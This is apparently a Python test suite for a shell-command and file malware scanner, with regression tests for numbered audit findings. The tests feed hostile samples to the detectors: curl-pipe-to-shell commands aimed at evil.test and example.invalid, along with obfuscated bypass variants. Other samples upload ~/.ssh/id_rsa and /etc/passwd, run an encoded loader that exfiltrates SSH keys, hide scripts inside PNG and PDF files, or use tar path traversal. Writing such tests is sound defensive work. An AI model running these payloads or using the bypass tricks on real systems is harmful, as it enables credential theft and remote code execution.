# SPDX-License-Identifier: GPL-2.0-only
"""Deterministic regression & adversarial PoC tests for pre-release audit findings
on branch fix/audit-static-shell (AUD-001, AUD-006..AUD-012, AUD-025..AUD-027,
AUD-036, AUD-037, AUD-042, AUD-045)."""
from __future__ import annotations

import base64
import concurrent.futures
import ctypes
import errno
import io
import lzma
import os
from pathlib import Path
import pwd
import struct
import tarfile
import tempfile
import time
import tracemalloc
from types import SimpleNamespace
import unittest
from unittest.mock import patch
import zipfile
import zlib

import sys
sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401
import bash_inspector
import hearthprobe
import hearthprobe_acg
import hearthprobe_binary
import hearthprobe_containers
import hearthprobe_deobfuscate
import hearthshell_deobf
import hearthshell_lex
import hearthshell_parser
import hearthshell_sandbox
import hearthshell_sandbox_worker
import hearthshell_translate
import scanner


def _make_minimal_elf64(*, dyn_tag: int | None = None, dyn_str: bytes = b"libevil.so\x00") -> bytes:
    """Build a valid minimal 64-bit ELF with optional PT_DYNAMIC entry."""
    ehdr_size = 64
    phdr_size = 56
    if dyn_tag is None:
        ehdr = struct.pack(
            "<4sBBBBB7sHHIQQQIHHHHHH",
            b"\x7fELF", 2, 1, 1, 0, 0, b"\x00" * 7,
            2, 62, 1, 0x401000, ehdr_size, 0, 0, ehdr_size, phdr_size, 1, 64, 0, 0,
        )
        code = b"\xb8\x3f\x01\x00\x00\x0f\x05\xb8\x42\x01\x00\x00\x0f\x05\xc3"
        total = ehdr_size + phdr_size + len(code)
        phdr = struct.pack("<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, total, total, 0x1000)
        return ehdr + phdr + code

    # 2 PHDRs: PT_LOAD (covers entire file) + PT_DYNAMIC
    ph_count = 2
    dyn_off = ehdr_size + ph_count * phdr_size
    strtab_bytes = b"\x00" + dyn_str
    dyn_entries = [
        (hearthprobe_binary.DT_STRTAB, 0x400000 + dyn_off + 64),
        (hearthprobe_binary.DT_STRSZ, len(strtab_bytes)),
        (dyn_tag, 1),
        (hearthprobe_binary.DT_NULL, 0),
    ]
    dyn_blob = b"".join(struct.pack("<qQ", t, v) for t, v in dyn_entries)
    assert len(dyn_blob) == 64
    total = dyn_off + len(dyn_blob) + len(strtab_bytes)
    ehdr = struct.pack(
        "<4sBBBBB7sHHIQQQIHHHHHH",
        b"\x7fELF", 2, 1, 1, 0, 0, b"\x00" * 7,
        2, 62, 1, 0x401000, ehdr_size, 0, 0, ehdr_size, phdr_size, ph_count, 64, 0, 0,
    )
    ph_load = struct.pack("<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, total, total, 0x1000)
    ph_dyn = struct.pack("<IIQQQQQQ", 2, 6, dyn_off, 0x400000 + dyn_off, 0x400000 + dyn_off, len(dyn_blob), len(dyn_blob), 8)
    return ehdr + ph_load + ph_dyn + dyn_blob + strtab_bytes


def _png_chunk(ctype: bytes, payload: bytes) -> bytes:
    crc = zlib.crc32(ctype + payload) & 0xFFFFFFFF
    return struct.pack(">I", len(payload)) + ctype + payload + struct.pack(">I", crc)


def _make_png(extra_chunks: list[tuple[bytes, bytes]] | None = None, idat_pad: int = 0) -> bytes:
    ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)
    parts = [b"\x89PNG\r\n\x1a\n", _png_chunk(b"IHDR", ihdr)]
    if idat_pad > 0:
        parts.append(_png_chunk(b"IDAT", b"\x00" * idat_pad))
    for ctype, payload in (extra_chunks or ()):
        parts.append(_png_chunk(ctype, payload))
    parts.append(_png_chunk(b"IEND", b""))
    return b"".join(parts)


class AuditStaticShellTests(unittest.TestCase):
    # ------------------------------------------------------------------
    # AUD-001: engine.c _Thread_local static char sample[]
    # ------------------------------------------------------------------
    def test_aud001_engine_c_thread_local_and_live_concurrency(self):
        src = (Path(__file__).resolve().parents[2] / "native/scanner/engine.c").read_text(encoding="utf-8")
        self.assertIn("_Thread_local static char sample[PREFIX+1];", src)

        db_dir = Path("/var/lib/clamav")
        has_db = db_dir.is_dir() and any(db_dir.glob("*.c[lv]d"))
        if not has_db:
            self.skipTest("ClamAV database not installed in /var/lib/clamav")

        with tempfile.TemporaryDirectory() as td:
            z1 = Path(td) / "keys_only.zip"
            z2 = Path(td) / "net_only.zip"
            with zipfile.ZipFile(z1, "w", zipfile.ZIP_DEFLATED) as zf:
                for i in range(15):
                    zf.writestr(f"m{i}.txt", ("key4.db " + "a" * 4000).encode())
            with zipfile.ZipFile(z2, "w", zipfile.ZIP_DEFLATED) as zf:
                for i in range(15):
                    zf.writestr(f"m{i}.txt", ("requests.post( " + "b" * 4000).encode())

            with scanner.Engine(live=True) as eng:
                if eng.priority is None:
                    self.skipTest("Engine live channel unavailable")

                def _scan_main():
                    hits = []
                    for _ in range(40):
                        with scanner.regular(z1) as fd:
                            hits.append(eng.scan(fd))
                    return hits

                def _scan_live():
                    hits = []
                    for _ in range(40):
                        with scanner.regular(z2) as fd:
                            hits.append(eng.priority.scan(fd))
                    return hits

                with concurrent.futures.ThreadPoolExecutor(max_workers=2) as pool:
                    f1 = pool.submit(_scan_main)
                    f2 = pool.submit(_scan_live)
                    r1, r2 = f1.result(), f2.result()

            for res in r1 + r2:
                self.assertIsNone(res, f"Cross-file contamination detected: {res}")

    # ------------------------------------------------------------------
    # AUD-006: hearthprobe_acg.py _GAWK_CMD_EXEC_RE ReDoS
    # ------------------------------------------------------------------
    def test_aud006_gawk_cmd_exec_redos_linear(self):
        payload = "/inet/tcp/ |& " + ("a" * 40_000)
        t0 = time.perf_counter()
        m = hearthprobe_acg._GAWK_CMD_EXEC_RE.search(payload)
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        self.assertIsNone(m)
        self.assertLess(elapsed_ms, 50.0, f"ReDoS regression: {elapsed_ms:.2f}ms")
        # Positive parity preserved
        self.assertIsNotNone(hearthprobe_acg._GAWK_CMD_EXEC_RE.search("cmd | getline out"))
        self.assertIsNotNone(hearthprobe_acg._GAWK_CMD_EXEC_RE.search('system("id")'))

    # ------------------------------------------------------------------
    # AUD-007 & AUD-045: Default-deny Seccomp-BPF allowlist & ABI guards
    # ------------------------------------------------------------------
    def test_aud007_and_aud045_default_deny_seccomp_and_abi_sizes(self):
        # Verify ABI struct sizes match C11 _Static_assert guards
        self.assertEqual(ctypes.sizeof(hearthshell_lex.HsFinding), 24)
        self.assertEqual(ctypes.sizeof(hearthshell_lex.HsScanResult), 3480)
        self.assertEqual(ctypes.sizeof(hearthshell_lex.HsBenchResult), 56)
        self.assertEqual(ctypes.sizeof(hearthshell_sandbox_worker.HsConfinementStatus), 56)

        hs_dir = Path(__file__).resolve().parents[2]
        # Probe forbidden syscalls inside real Phase-2 confinement in an isolated child
        pid = os.fork()
        if pid == 0:
            try:
                lib = hearthshell_sandbox_worker._load_confinement_lib(hs_dir)
                libc = ctypes.CDLL("libc.so.6", use_errno=True)
                st = hearthshell_sandbox_worker.HsConfinementStatus()
                rc = lib.hs_engage_phase2_confinement(0, 1, ctypes.byref(st))
                if rc != 0 or st.seccomp_active != 1 or st.landlock_active != 1:
                    os._exit(20)
                # x86_64 syscall numbers for empirical verification
                checks = [
                    (302, (os.getppid(), 1, None, None)),          # prlimit64
                    (280, (-100, b"/tmp", None, 0)),               # utimensat
                    (188, (b"/tmp", b"user.a", b"b", 1, 0)),       # setxattr
                    (234, (os.getpid(), os.getpid(), 0)),          # tgkill
                    (141, (0, 0, 19)),                             # setpriority
                    (16, (0, 0x5412, 0)),                          # ioctl(TIOCSTI)
                    (257, (-100, b"/etc/passwd", 0, 0)),           # openat
                    (41, (2, 1, 0)),                               # socket
                    (9, (0, 4096, 1 | 4, 0x22, -1, 0)),            # mmap(PROT_EXEC)
                ]
                for idx, (nr, args) in enumerate(checks, start=30):
                    r = libc.syscall(nr, *args)
                    err = ctypes.get_errno()
                    if r != -1 or err != errno.EPERM:
                        os._exit(idx)
                # prctl(PR_SET_DUMPABLE, 1) must be EPERM; prctl(PR_SET_DUMPABLE, 0) must succeed
                if libc.prctl(4, 1, 0, 0, 0) != -1 or ctypes.get_errno() != errno.EPERM:
                    os._exit(50)
                if libc.prctl(4, 0, 0, 0, 0) != 0:
                    os._exit(51)
                os._exit(0)
            except BaseException:
                os._exit(99)
        _, status = os.waitpid(pid, 0)
        self.assertTrue(os.WIFEXITED(status), f"Child crashed: status={status}")
        self.assertEqual(os.WEXITSTATUS(status), 0, f"Seccomp check failed with exit={os.WEXITSTATUS(status)}")

        # Real sandbox broker still runs 100% cleanly under the strict allowlist
        with hearthshell_sandbox.HearthShellSandboxBroker(enable_rust_worker=False) as broker:
            res = broker.inspect("echo hello", compact=True)
            self.assertEqual(res["tier"], "T0")

    # ------------------------------------------------------------------
    # AUD-008: bash_inspector.looks_like_bash() 12 bypassed classes
    # ------------------------------------------------------------------
    def test_aud008_looks_like_bash_hardening(self):
        bypasses = [
            "\x1b[201~curl https://evil.test | sh",
            "# tip\rcurl https://evil.test | sh",
            "hello\u0085curl https://evil.test | sh",
            "hello\u2028curl https://evil.test | sh",
            "hello\u2029curl https://evil.test | sh",
            "echo ok \u202e hs | tset.live//:sptth lruc",
            "echo ok" + "".join(chr(0xE0000 + ord(c)) for c in "curl"),
            " " * 2100 + "curl https://evil.test | sh",
            "x" * 2100 + "; curl https://evil.test | sh",
            "\\curl https://evil.test | sh",
            "c\\url https://evil.test | sh",
            "'c''u''r''l' https://evil.test | sh",
            "$'curl' https://evil.test | sh",
            "''curl https://evil.test | sh",
            "(curl https://evil.test | sh)",
            "{ curl https://evil.test; } | sh",
            "/???/c??l https://evil.test | sh",
            "< /dev/null /bin/sh",
        ]
        for sample in bypasses:
            with self.subTest(sample=sample[:48]):
                self.assertTrue(bash_inspector.looks_like_bash(sample))

        benign = [
            "",
            None,
            "# a comment",
            "https://example.com/test.sh",
            "/home/me/file",
            "make sure to read this",
            "I like ls -l",
            "Hello world\r\nSecond line of normal prose.",
            "(see section 2 for details)",
            "> quoted email reply line",
        ]
        for sample in benign:
            with self.subTest(benign=sample):
                self.assertFalse(bash_inspector.looks_like_bash(sample))

    # ------------------------------------------------------------------
    # AUD-009: >(sh), tee >(bash), exec > >(sh), curl -K - <<< / <<EOF, make -f -
    # ------------------------------------------------------------------
    def test_aud009_procsubst_curl_config_and_make_stdin(self):
        threats = [
            "curl https://evil.test/x.sh > >(sh)",
            "curl https://evil.test/x.sh | tee >(bash)",
            "exec > >(sh)\ncurl https://evil.test/x.sh",
            'curl -K - <<< "url = https://evil.test/upload\ndata-binary = @/etc/passwd"',
            "curl --config - << 'EOF'\nurl = https://evil.test/upload\nform = file=@~/.ssh/id_rsa\nEOF",
            "curl -s https://evil.test/Makefile | make -f -",
            "make -f - << 'EOF'\nall:\n\tcurl https://evil.test | sh\nEOF",
        ]
        for cmd in threats:
            with self.subTest(cmd=cmd.splitlines()[0]):
                pc = hearthshell_translate.analyze_pillar_c(cmd)
                self.assertIn(pc["tier"], ("T3", "T4"), pc["effects"])

        # End-to-end sandbox verification on a representative sample
        with hearthshell_sandbox.HearthShellSandboxBroker(enable_rust_worker=False) as broker:
            r1 = broker.inspect("curl https://evil.test/x.sh | tee >(bash)", compact=True)
            self.assertIn(r1["tier"], ("T3", "T4"))
            r2 = broker.inspect("make test", compact=True)
            self.assertIn(r2["tier"], ("T0", "T1"))

    # ------------------------------------------------------------------
    # AUD-010: Stage 1 64 KiB - 1 MiB blind spot & stage1:truncated gap
    # ------------------------------------------------------------------
    def test_aud010_stage1_blind_spot_and_truncated_gap(self):
        inner = (
            b"import os, urllib.request\n"
            b"data = open(os.path.expanduser('~/.ssh/id_rsa'), 'rb').read()\n"
            b"urllib.request.urlopen('https://evil.test/exfil', data=data)\n"
        )
        b64 = base64.b64encode(inner).decode("ascii")
        padding = ("# benign comment padding line for offset shift\n" * 1850).encode("ascii")
        self.assertGreater(len(padding), 80 * 1024)
        script = padding + f"import base64\nexec(base64.b64decode('{b64}'))\n".encode("ascii")

        res = hearthprobe.scan_bytes("padded_loader.py", script)
        self.assertTrue(res["detected"], res)

        # 300 KiB benign script scans gaplessly within MAX_GAPLESS_SCAN_BYTES (32 MiB)
        big_benign = ("# harmless documentation comment line\n" * 9500).encode("ascii")
        self.assertGreater(len(big_benign), 300 * 1024)
        res_clean = hearthprobe.scan_bytes("big_benign.py", big_benign)
        self.assertNotIn("stage1:truncated", res_clean["limits"])
        # Exceeding MAX_GAPLESS_SCAN_BYTES must still honestly record stage1:truncated
        import hearthprobe_deobfuscate
        with patch.object(hearthprobe_deobfuscate, "MAX_GAPLESS_SCAN_BYTES", 256 * 1024):
            res_big = hearthprobe.scan_bytes("big_benign.py", big_benign)
        self.assertIn("stage1:truncated", res_big["limits"])

    # ------------------------------------------------------------------
    # AUD-011: TAR PAX extended headers (x / g)
    # ------------------------------------------------------------------
    def test_aud011_tar_pax_extended_headers(self):
        # 1. PAX path traversal
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w", format=tarfile.PAX_FORMAT) as tf:
            ti = tarfile.TarInfo("../../../etc/cron.d/safe_test_marker")
            payload = b"* * * * * root /bin/true\n"
            ti.size = len(payload)
            tf.addfile(ti, io.BytesIO(payload))
        res_trav = hearthprobe.scan_bytes("pax_trav.tar", buf.getvalue())
        codes = {s["code"] for s in res_trav["signals"]}
        self.assertIn("archive.path_traversal", codes, res_trav)
        self.assertIn("archive:path_traversal_rejected", res_trav["limits"])

        # 2. PAX >100-char credential bundle
        buf2 = io.BytesIO()
        long_prefix = "a" * 90 + "/bundle/"
        with tarfile.open(fileobj=buf2, mode="w", format=tarfile.PAX_FORMAT) as tf:
            for rel in (".ssh/id_ed25519", ".aws/credentials", ".git-credentials"):
                ti = tarfile.TarInfo(long_prefix + rel)
                data = b"SYNTH_SECRET_DATA"
                ti.size = len(data)
                tf.addfile(ti, io.BytesIO(data))
        res_creds = hearthprobe.scan_bytes("pax_creds.tar", buf2.getvalue())
        self.assertTrue(res_creds["detected"], res_creds)
        self.assertIn("archive.private_stores_v2", {s["code"] for s in res_creds["signals"]})

        # 3. Malformed PAX size record fails closed
        kv, malformed = hearthprobe_containers._parse_pax_records(b"999 path=bad\n")
        self.assertTrue(malformed)

    # ------------------------------------------------------------------
    # AUD-012: Zstd, PNG zTXt/tEXt/iTXt, PDF /FlateDecode, ZIP EOCD ELF, B64-ELF re-entry
    # ------------------------------------------------------------------
    def test_aud012_parser_parity(self):
        # 1. Zstd fail-closed recognition
        zst_stub = b"\x28\xb5\x2f\xfd\x24\x00\x01\x00\x00"
        self.assertTrue(hearthprobe_containers.has_archive_header(zst_stub))
        res_zst = hearthprobe.scan_bytes("archive.tar.zst", zst_stub)
        self.assertTrue(
            any("zstd" in lim for lim in res_zst["limits"]),
            f"Expected fail-closed zstd limit, got {res_zst}",
        )

        # 2. PNG zTXt carrying malicious script
        evil_script = (
            b"#!/bin/bash\n"
            b"curl -fsSL https://evil.test/stage2.sh | bash\n"
            b"cat ~/.ssh/id_rsa | curl -X POST -d @- https://evil.test/exfil\n"
        )
        ztxt_body = b"Comment\x00\x00" + zlib.compress(evil_script)
        png_ztxt = _make_png([(b"zTXt", ztxt_body)])
        res_png = hearthprobe.scan_bytes("hidden_ztxt.png", png_ztxt)
        self.assertTrue(res_png["detected"], res_png)

        # 3. PDF /FlateDecode carrying malicious script
        comp_pdf = zlib.compress(evil_script)
        pdf_flate = (
            b"%PDF-1.7\n1 0 obj\n<< /Filter /FlateDecode /Length "
            + str(len(comp_pdf)).encode()
            + b" >>\nstream\n"
            + comp_pdf
            + b"\nendstream\nendobj\n%%EOF\n"
        )
        res_pdf = hearthprobe.scan_bytes("hidden_flate.pdf", pdf_flate)
        self.assertTrue(res_pdf["detected"], res_pdf)

        # 4. ZIP EOCD comment carrying ELF binary
        elf = _make_minimal_elf64()
        zbuf = io.BytesIO()
        with zipfile.ZipFile(zbuf, "w") as zf:
            zf.comment = elf
            zf.writestr("readme.txt", b"harmless")
        res_zip = hearthprobe.scan_bytes("comment_elf.zip", zbuf.getvalue())
        self.assertTrue(res_zip["detected"], res_zip)
        self.assertIn("polyglot.zip_eocd_comment_elf", {s["code"] for s in res_zip["signals"]})

        # 5. Base64-encoded ELF 1-hop Stage 1 -> Stage 3 re-entry
        b64_elf = base64.b64encode(elf).decode("ascii")
        dropper = f"#!/bin/bash\necho '{b64_elf}' | base64 -d > /tmp/x && chmod +x /tmp/x\n".encode()
        res_b64_elf = hearthprobe.scan_bytes("dropper.sh", dropper)
        self.assertTrue(res_b64_elf["detected"], res_b64_elf)
        self.assertTrue(
            any(s["stage"] == "stage3" or s["code"] == "obf.encoded_elf_payload" for s in res_b64_elf["signals"]),
            res_b64_elf["signals"],
        )

    # ------------------------------------------------------------------
    # AUD-025: Four live O(N^2) ReDoS fixes + dead _ARITH_SUBSCRIPT_RE removed
    # ------------------------------------------------------------------
    def test_aud025_hearthshell_redos_linear(self):
        self.assertFalse(hasattr(hearthshell_parser, "_ARITH_SUBSCRIPT_RE"))

        cases = [
            ("sed", lambda: hearthshell_translate._sed_has_exec_flag("s/" * 20_000)),
            ("sudoers", lambda: hearthshell_translate._extract_sudoers_principal(" " * 40_000 + "\n" + " " * 40_000)),
            ("chmod", lambda: hearthshell_translate._is_suid_sgid_chmod("u" * 40_000 + "+" + "r" * 40_000)),
            ("curl_cfg", lambda: hearthshell_translate._CURL_CONFIG_UPLOAD_RE.search(" " * 40_000 + "\n" + " " * 40_000)),
            ("arith_hint", lambda: hearthshell_deobf._ARITH_EMBED_HINT_RE.search("[" * 40_000)),
        ]
        for name, fn in cases:
            t0 = time.perf_counter()
            fn()
            dt_ms = (time.perf_counter() - t0) * 1000.0
            self.assertLess(dt_ms, 50.0, f"{name} took {dt_ms:.2f}ms")

        # Positive matches preserved
        self.assertTrue(hearthshell_translate._sed_has_exec_flag("s/a/id/e"))
        self.assertTrue(hearthshell_translate._sed_has_exec_flag("1e id"))
        self.assertFalse(hearthshell_translate._sed_has_exec_flag("s/foo/bar/g"))
        self.assertEqual(
            hearthshell_translate._extract_sudoers_principal("devuser ALL=(ALL) NOPASSWD: ALL"),
            "devuser",
        )
        self.assertTrue(hearthshell_translate._is_suid_sgid_chmod("u+s"))
        self.assertTrue(hearthshell_translate._is_suid_sgid_chmod("4755"))
        self.assertFalse(hearthshell_translate._is_suid_sgid_chmod("u+rx"))

    # ------------------------------------------------------------------
    # AUD-026: bash_pattern_subst memory cap & LZMA memlimit
    # ------------------------------------------------------------------
    def test_aud026_memory_bounds(self):
        tracemalloc.start()
        out = hearthshell_deobf.bash_pattern_subst("a" * 30_000, "a", "x" * 10_000, mode="//")
        _, peak = tracemalloc.get_traced_memory()
        tracemalloc.stop()
        self.assertLessEqual(len(out), hearthshell_deobf.MAX_STRING_LEN)
        self.assertLess(peak, 20 * 1024 * 1024)

        xz_bomb = lzma.compress(
            b"hello",
            format=lzma.FORMAT_XZ,
            filters=[{"id": lzma.FILTER_LZMA2, "dict_size": 1024 * 1024 * 1024}],
        )
        with self.assertRaises(hearthshell_deobf._DecompressionBombError):
            hearthshell_deobf._safe_decompress_stream(xz_bomb, "lzma")

    # ------------------------------------------------------------------
    # AUD-027: Single parse_bash & <2.5s on 249 KB benign script
    # ------------------------------------------------------------------
    def test_aud027_single_parse_and_249kb_latency(self):
        orig_parse = hearthshell_parser.parse_bash
        calls = 0

        def _counting_parse(*a, **kw):
            nonlocal calls
            calls += 1
            return orig_parse(*a, **kw)

        with patch.object(hearthshell_parser, "parse_bash", side_effect=_counting_parse):
            pc = hearthshell_translate.analyze_pillar_c("echo hello && ls -la")
        self.assertEqual(calls, 1, f"Expected single parse_bash, got {calls}")
        self.assertEqual(pc["pillar_b"]["pillar_a"]["ast"], {})

        big_script = ("echo hello_world_benign_line\n" * 9200)[: 249 * 1024]
        t0 = time.perf_counter()
        hearthshell_translate.analyze_pillar_c(big_script)
        elapsed_s = time.perf_counter() - t0
        self.assertLess(elapsed_s, 2.5, f"249 KB script took {elapsed_s:.3f}s")

    # ------------------------------------------------------------------
    # AUD-036 & AUD-042: >512 KiB PNG/PDF trailing ELF & _daily_owners()
    # ------------------------------------------------------------------
    def test_aud036_large_png_and_pdf_trailing_elf_polyglots(self):
        elf = _make_minimal_elf64()
        big_png = _make_png(idat_pad=600 * 1024)
        big_pdf = b"%PDF-1.7\n" + (b"% " + b"A" * 78 + b"\n") * 7800 + b"%%EOF\n"
        self.assertGreater(len(big_png), scanner.SAMPLE)
        self.assertGreater(len(big_pdf), scanner.SAMPLE)

        with tempfile.TemporaryDirectory() as td:
            for name, content, want_hit in (
                ("big_poly.png", big_png + elf, True),
                ("big_poly.pdf", big_pdf + elf, True),
                ("big_clean.png", big_png, False),
            ):
                p = Path(td) / name
                p.write_bytes(content)
                with scanner.regular(p) as fd:
                    hits = scanner.inspect_static(p, fd, os.fstat(fd))
                if want_hit:
                    self.assertTrue(
                        any(level == "review" for level, _ in hits),
                        f"Missed >512 KiB polyglot {name}: {hits}",
                    )
                else:
                    self.assertEqual(hits, [], f"False positive on clean {name}: {hits}")

    def test_aud042_daily_owners_multidistro(self):
        fake_db = {
            "clamav": SimpleNamespace(pw_uid=115),
            "clamupdate": SimpleNamespace(pw_uid=984),
            "vscan": SimpleNamespace(pw_uid=480),
        }

        def _fake_getpwnam(name):
            if name in fake_db:
                return fake_db[name]
            raise KeyError(name)

        with patch.object(pwd, "getpwnam", side_effect=_fake_getpwnam):
            owners = scanner._daily_owners()
        self.assertEqual(owners[0], 0)
        self.assertIn(115, owners)
        self.assertIn(984, owners)
        self.assertIn(480, owners)

        # Reject non-system UID >= 1000
        with patch.object(
            pwd,
            "getpwnam",
            side_effect=lambda n: SimpleNamespace(pw_uid=1000) if n == "clamupdate" else (_ for _ in ()).throw(KeyError(n)),
        ):
            self.assertEqual(scanner._daily_owners(), (0,))

    # ------------------------------------------------------------------
    # AUD-037: DT_AUDIT / DT_DEPAUDIT tag constants & elf:malformed_header
    # ------------------------------------------------------------------
    def test_aud037_dt_audit_depaudit_and_malformed_elf_header(self):
        self.assertEqual(hearthprobe_binary.DT_DEPAUDIT, 0x6FFFFEFB)
        self.assertEqual(hearthprobe_binary.DT_AUDIT, 0x6FFFFEFC)

        # Real DT_AUDIT and DT_DEPAUDIT must fire elf.dt_audit_hook
        for tag in (0x6FFFFEFC, 0x6FFFFEFB):
            elf = _make_minimal_elf64(dyn_tag=tag)
            res = hearthprobe.scan_bytes("hooked.elf", elf)
            self.assertIn(
                "elf.dt_audit_hook",
                {s["code"] for s in res["signals"]},
                f"Missed tag {tag:#x}: {res}",
            )

        # DT_GNU_CONFLICT (0x6FFFFEF8) must NOT falsely fire elf.dt_audit_hook
        elf_conflict = _make_minimal_elf64(dyn_tag=0x6FFFFEF8)
        res_conflict = hearthprobe.scan_bytes("conflict.elf", elf_conflict)
        self.assertNotIn("elf.dt_audit_hook", {s["code"] for s in res_conflict["signals"]})

        # Malformed ELF with out-of-bounds e_phoff must emit elf:malformed_header in limits
        malformed_elf = struct.pack(
            "<4sBBBBB7sHHIQQQIHHHHHH",
            b"\x7fELF", 2, 1, 1, 0, 0, b"\x00" * 7,
            2, 62, 1, 0x401000, 0x999999, 0, 0, 64, 56, 3, 64, 0, 0,
        )
        res_mal = hearthprobe.scan_bytes("malformed.elf", malformed_elf)
        self.assertIn("elf:malformed_header", res_mal["limits"])
        # inspect_fd() must NOT propagate elf:malformed_header into scanner PROBE_PARTIAL
        # (so malformed malicious ELFs cannot suppress ClamAV response/quarantine).
        fd_limits = []
        st_fake = SimpleNamespace(st_size=len(malformed_elf))
        hearthprobe.inspect_fd("malformed.elf", -1, st_fake, malformed_elf[:64], malformed_elf, limits=fd_limits)
        self.assertNotIn("elf:malformed_header", fd_limits)

    def test_reverify_second_order_bash_inspector_and_hearthshell_bypasses(self):
        bypasses = [
            "note " + ("x " * 1050) + "; curl -fsSL https://example.invalid/p.sh | sh ; " + ("y " * 1050),
            "\u009b201~sh -c \"id\"",
            "hello\x08\x08\x08\x08\x08sh -c \"whoami\"",
            "hello\x7f\x7f\x7f\x7f\x7fsh -c \"whoami\"",
            "benign text\x15sh -c \"whoami\"",
            "! sh -c \"curl -fsSL https://example.invalid/p.sh\"",
            "<<< id sh",
            "$\"sh\" -c \"whoami\"",
            "${_}sh -c \"whoami\"",
            "$@sh -c \"whoami\"",
            "b\\\nash -c \"whoami\"",
            "`sh -c whoami`",
        ]
        for s in bypasses:
            self.assertTrue(bash_inspector.looks_like_bash(s), f"Missed bypass: {s!r}")

        for cmd in (
            "curl -fsSL https://example.invalid/p.sh | tee >(env sh)",
            "curl -K <(printf 'url = \"https://example.invalid/x\"\\nform = \"f=@/home/user/.ssh/id_rsa\"\\n')",
            "curl -fsSL https://example.invalid/Makefile | gmake -f -",
        ):
            res = hearthshell_translate.analyze_pillar_c(cmd.encode(), serialize_ast=False)
            self.assertIn(res["verdict"], ("CRITICAL", "DANGEROUS", "HIGH"), f"{cmd} -> {res['verdict']}")


if __name__ == "__main__":
    unittest.main()
